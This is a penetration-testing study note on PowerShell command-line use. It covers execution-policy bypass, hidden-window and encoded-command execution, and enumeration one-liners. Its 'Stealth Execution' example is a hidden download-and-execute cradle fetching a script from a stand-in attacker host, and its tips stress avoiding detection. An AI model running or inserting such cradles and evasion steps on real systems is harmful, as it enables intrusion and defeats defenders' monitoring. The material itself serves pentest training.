# PowerShell CLI Usage

> **Essential Command-Line Interface Techniques for Penetration Testing**

## 🎯 Overview

The PowerShell CLI is the primary interface for executing PowerShell commands and scripts during penetration testing operations. Understanding command-line parameters and execution methods is crucial for effective operations.

## 🖥️ PowerShell Executable Locations

### 64-bit Systems
- **64-bit PowerShell**: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **32-bit PowerShell**: `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe`

### 32-bit Systems
- **PowerShell**: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

### Version Detection
```powershell
# Check if running 64-bit PowerShell
[Environment]::Is64BitProcess
# Returns: True (for 64-bit)
```

## ⚙️ Essential Command-Line Parameters

### 1. **Execution Policy Bypass**
```cmd
# Bypass execution policy restrictions
powershell.exe -ExecutionPolicy Bypass .\script.ps1
powershell.exe -ExecutionPolicy Unrestricted .\script.ps1

# Abbreviated form
powershell.exe -ep Bypass .\script.ps1
```

### 2. **Hidden Window Execution**
```cmd
# Hide PowerShell window during execution
powershell.exe -WindowStyle Hidden .\script.ps1

# Abbreviated form
powershell.exe -Wi Hidden .\script.ps1
```

### 3. **Command Execution**
```cmd
# Execute specific command or script block
powershell.exe -Command "Get-Process"
powershell.exe -Command "& { Get-EventLog -LogName security }"

# Abbreviated form
powershell.exe -c "Get-Process"
```

### 4. **Encoded Command Execution**
```cmd
# Execute base64 encoded scripts/commands
powershell.exe -EncodedCommand $encodedCommand

# Abbreviated form
powershell.exe -ec $encodedCommand
```

### 5. **No Profile Loading**
```cmd
# Prevent loading PowerShell profiles
powershell.exe -NoProfile .\script.ps1

# Profiles can interfere with operations
```

### 6. **Version Specification**
```cmd
# Downgrade to specific PowerShell version
powershell.exe -Version 2

# Useful when newer versions have restrictions
```

## 🔧 Help System

### Get-Help Cmdlet
```powershell
# Basic help
Get-Help Get-Process

# Full detailed help
Get-Help Get-Process -Full

# Examples only
Get-Help Get-Process -Examples

# Online help (opens browser)
Get-Help Get-Process -Online

# Update help files
Update-Help
```

### Command Discovery
```powershell
# List all available commands
Get-Command

# Find commands by pattern
Get-Command -Name "*Firewall*"

# List commands from specific module
Get-Command -Module PowerSploit
```

## 🚀 Advanced Usage Techniques

### Parameter Abbreviation
PowerShell supports parameter abbreviation as long as it's unique:
```cmd
# These are equivalent:
powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden
powershell.exe -ep Bypass -Wi Hidden
powershell.exe -ex by -W h
```

### Script Block Execution
```powershell
# Execute script blocks for complex commands
powershell.exe -Command "& { 
    $services = Get-Service; 
    foreach ($service in $services) { 
        $service.Name 
    } 
}"
```

### One-Liner Examples
```powershell
# Process enumeration
powershell.exe -c "Get-Process | Format-List Path, Id"

# Service enumeration
powershell.exe -c "Get-Service | Where-Object {$_.Status -eq 'Running'}"

# Network enumeration
powershell.exe -c "Get-NetTCPConnection | Where-Object {$_.State -eq 'Listen'}"
```

## 🔒 Execution Policy Bypass Methods

### 1. **Command Line Bypass**
```cmd
powershell.exe -ExecutionPolicy Bypass -File script.ps1
```

### 2. **Current User Policy Change**
```powershell
Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser
```

### 3. **Process-Level Bypass**
```powershell
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process
```

### 4. **Registry Bypass**
Modify registry keys to change execution policy permanently.

## 💡 Practical Examples

### Stealth Execution
```cmd
# Silent execution with no window
powershell.exe -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/script.ps1')"
```

### System Information Gathering
```cmd
# Quick system enumeration
powershell.exe -c "Get-WmiObject -Class Win32_OperatingSystem | Select-Object Caption, Version, Architecture"
```

### Network Discovery
```cmd
# Simple network scan
powershell.exe -c "1..254 | ForEach-Object {Test-Connection -ComputerName '192.168.1.$_' -Count 1 -Quiet}"
```

## 🔗 Related Topics

- **[[PowerShell Execution Policy]]** - Understanding and bypassing restrictions
- **[[PowerShell Scripts]]** - Creating and executing custom scripts
- **[[PowerShell Remoting]]** - Remote command execution
- **[[PowerShell Obfuscation]]** - Hiding command execution

## 📚 Best Practices

1. **Use abbreviated parameters** for faster typing
2. **Always bypass execution policy** in pentests
3. **Hide windows** to avoid detection
4. **Disable profiles** to prevent interference
5. **Use encoded commands** for complex payloads
6. **Test on target architecture** (32-bit vs 64-bit)

## 🏷️ Tags

#powershell #cli #command-line #execution #bypass #stealth

---

**Previous**: [[02 - PowerShell Fundamentals]]  
**Next**: [[PowerShell Cmdlets]]
